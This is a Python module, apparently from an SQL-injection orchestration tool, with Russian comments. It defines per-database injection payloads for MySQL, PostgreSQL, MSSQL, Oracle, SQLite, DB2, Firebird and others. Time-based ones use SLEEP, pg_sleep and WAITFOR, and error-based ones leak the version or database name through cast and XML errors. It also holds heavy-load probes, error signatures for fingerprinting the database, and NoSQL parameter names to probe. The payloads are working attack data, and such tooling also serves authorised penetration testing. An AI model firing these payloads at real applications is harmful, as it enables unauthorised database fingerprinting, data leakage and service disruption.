"""
sqlo/payloads/detect.py — детект-пейлоады и сигнатуры ошибок по СУБД.

Перенесено из sqli_orchestrator.py (DETECT_PAYLOADS / ERROR_SIGNATURES /
NOSQL_*), плюс улучшение п.11 ТЗ: добавлены error-based константы для
списочных СУБД (были только time-based — теперь детект быстрее и не
зависит от задержек сети).
"""
from __future__ import annotations

import sqlo.core.compat  # noqa: F401  (sys.path для плоских модулей оригинала)

try:
    from db_matrix import NOSQL_DBMS as _DBM_NOSQL  # внешний реестр NoSQL
except ImportError:  # db_matrix недоступен — внутренний набор остаётся
    _DBM_NOSQL = set()

# ---------------------------------------------------------------------------
# Time/error-based детект (оригинал + error-based дополнения)
# ---------------------------------------------------------------------------
DETECT_PAYLOADS: dict[str, list[str]] = {
    "mysql": ["' AND SLEEP(5)-- -",
              "' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)-- -",
              "1' AND SLEEP(5)#",
              # --- improved (п.11): error-based, мгновенный детект ---
              "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION(),0x7e))-- -",
              "' AND updatexml(1,CONCAT(0x7e,(SELECT @@version),0x7e),1)-- -",
              "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),"
              "FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS "
              "GROUP BY x)a)-- -"],
    "mariadb": ["' AND SLEEP(5)-- -",
                "' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)-- -",
                "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION(),0x7e))-- -"],
    "postgresql": ["'; SELECT pg_sleep(5)--",
                   "' AND (SELECT 1 FROM pg_sleep(5))--",
                   "'; SELECT pg_sleep(5);--",
                   # improved: cast-error детект
                   "' AND CAST(current_database() AS INT)-- -",
                   "1::int"],
    "mssql": ["'; WAITFOR DELAY '0:0:5'--",
              "' AND 1=(SELECT 1 WAITFOR DELAY '0:0:5')--",
              "'; WAITFOR DELAY '0:0:5';--",
              # improved: convert-error детект
              "' AND CONVERT(int,@@version)-- -",
              "1' GROUP BY -- -"],
    "oracle": ["' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
               "' AND 1=(SELECT 1 FROM DUAL WHERE "
               "DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1)--",
               # improved: ctxsys error-based
               "' AND 1=CTXSYS.DRITHSX.SN(1,'[ORA-01920]')-- -"],
    "sqlite": ["' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000))))--",
               # improved: error-based
               "' AND 1=abs(-9223372036854775808)-- -",
               "' --"],
    "db2": ["' AND 1=(SELECT COUNT(*) FROM SYSIBM.SYSDUMMY1)--",
            "' AND (SELECT COUNT(*) FROM SYSIBM.SYSTABLES)>0--",
            "' AND 1=CAST('SQLO' AS INT)-- -"],
    "snowflake": ["'; SELECT SYSTEM$WAIT(5)--",
                  "' AND SYSTEM$WAIT(5) IS NOT NULL--"],
    "clickhouse": ["' AND sleep(3)--",
                   "' AND sleepEachRow(3)--",
                   "' AND 1=toInt32('SQLO')-- -"],
    "firebird": ["' AND 1=(SELECT 1 FROM RDB$DATABASE)--",
                 "' AND (SELECT COUNT(*) FROM RDB$RELATIONS)>0--",
                 "' AND 1=(SELECT 1/0 FROM RDB$DATABASE)--",
                 "' AND 1=(SELECT COUNT(*) FROM RDB$RELATIONS A, "
                 "RDB$RELATIONS B, RDB$RELATIONS C)--",
                 "' AND 1=(SELECT COUNT(*) FROM RDB$RELATIONS A, "
                 "RDB$RELATIONS B, RDB$RELATIONS C, RDB$RELATIONS D)--"],
    "informix": ["' AND 1=(SELECT 1 FROM systables)--",
                 "' AND 1=(SELECT 1/0 FROM systables WHERE tabid=1)--",
                 "' AND 1=(SELECT COUNT(*) FROM systables A, systables B, "
                 "systables C)--",
                 "' AND 1=(SELECT COUNT(*) FROM systables A, systables B, "
                 "systables C, systables D)--"],
    "hsqldb": ["'; CALL SLEEP(5)--",
               "' CALL SLEEP(5)--"],
    "access": ["' AND 1=1--",
               "' AND (SELECT COUNT(*) FROM MSysAccessObjects)>0--"],
    "sybase": ["'; WAITFOR DELAY '0:0:5'--"],
    "cassandra": ["' AND 1=1--"],
    "mongodb": [], "redis": [], "couchdb": [], "elasticsearch": [],
}

# Время-based только для СУБД, у которых есть SLEEP/WAITFOR
TIME_BASED_DBMS = {"mysql", "mariadb", "postgresql", "mssql", "oracle",
                   "sqlite", "snowflake", "clickhouse", "hsqldb", "sybase"}

NOSQL_DBMS = {"mongodb", "redis", "couchdb", "elasticsearch"}
try:
    NOSQL_DBMS.update(_DBM_NOSQL)
except Exception:
    pass

ERROR_SIGNATURES: dict[str, list[str]] = {
    "mysql": ["you have an error in your sql syntax", "warning: mysql",
              "mysql_fetch", "check the manual that corresponds"],
    "mariadb": ["mariadb", "you have an error in your sql syntax",
                "mysql_fetch"],
    "postgresql": ["postgresql", "pg_query", "syntax error at or near",
                   "pg_sleep", "psql:"],
    "mssql": ["microsoft sql server", "unclosed quotation mark",
              "odbc microsoft", "sqlserver", "incorrect syntax near",
              "[sql server]", "sql server native client"],
    "oracle": ["ora-", "oracle error", "oracle.jdbc",
               "oracle.manageddataaccess"],
    "sqlite": ["sqlite3.", "sqlite_", "sqlite exception",
               "sql logic error", "sqlite error"],
    "db2": ["sqlcode=-", "db2 sql error", "cli0111e", "sql0204n",
            "db2_", "db2exception"],
    "snowflake": ["sql compilation error", "snowflake", "000904",
                  "001003", "snowflake.jdbc"],
    "clickhouse": ["code: 62", "clickhouse", "syntax error: failed at",
                   "db::exception", "code: 47"],
    "firebird": ["dynamic sql error", "fbda", "sqlstate", "firebird",
                 "isc_", "unsuccessful metadata update"],
    "informix": ["informix", "odi", "sqlcode -201", "sqlcode -206",
                 "ixs-"],
    "hsqldb": ["hsqldb", "sqlstate:", "java.sql.sqlexception",
               "42504", "org.hsqldb"],
    "access": ["microsoft jet database engine",
               "microsoft ole db provider for odbc drivers",
               "syntax error in query expression",
               "syntax error in string",
               "syntax error (missing operator)"],
    "sybase": ["sybase", "adaptive server enterprise",
               "adaptive server", "sybase.jdbc"],
    "cassandra": ["cassandra", "invalidrequest", "syntaxexception",
                  "cql", "unconfigured table"],
}

NOSQL_ERROR_SIGS: dict[str, list[str]] = {
    "mongodb": ["MongoError", "E11000", "MongoServerError", "errmsg",
                "duplicate key error", "BSONObj"],
    "redis": ["ERR unknown command", "WRONGTYPE", "invalid reply",
              "Protocol error"],
    "couchdb": ["couchdb", "cannot execute", "invalid_field_name"],
    "elasticsearch": ["elasticsearch", "query_shard_exception",
                      "parsing_exception"],
}

NOSQL_PROBE_KEYS = ["username", "user", "login", "email", "password",
                    "name", "id", "q", "search", "filter", "query"]


def merge_extensions() -> None:
    """Подтянуть расширения из db_matrix (как в оригинале) безопасно."""
    try:
        from db_matrix import DETECT_PAYLOADS_EXT, ERROR_SIGNATURES_EXT
        for k, v in DETECT_PAYLOADS_EXT.items():
            DETECT_PAYLOADS.setdefault(k, [])
            for p in v:
                if p not in DETECT_PAYLOADS[k]:
                    DETECT_PAYLOADS[k].append(p)
        for k, v in ERROR_SIGNATURES_EXT.items():
            ERROR_SIGNATURES.setdefault(k, [])
            for s in v:
                if s not in ERROR_SIGNATURES[k]:
                    ERROR_SIGNATURES[k].append(s)
    except ImportError:
        pass


merge_extensions()
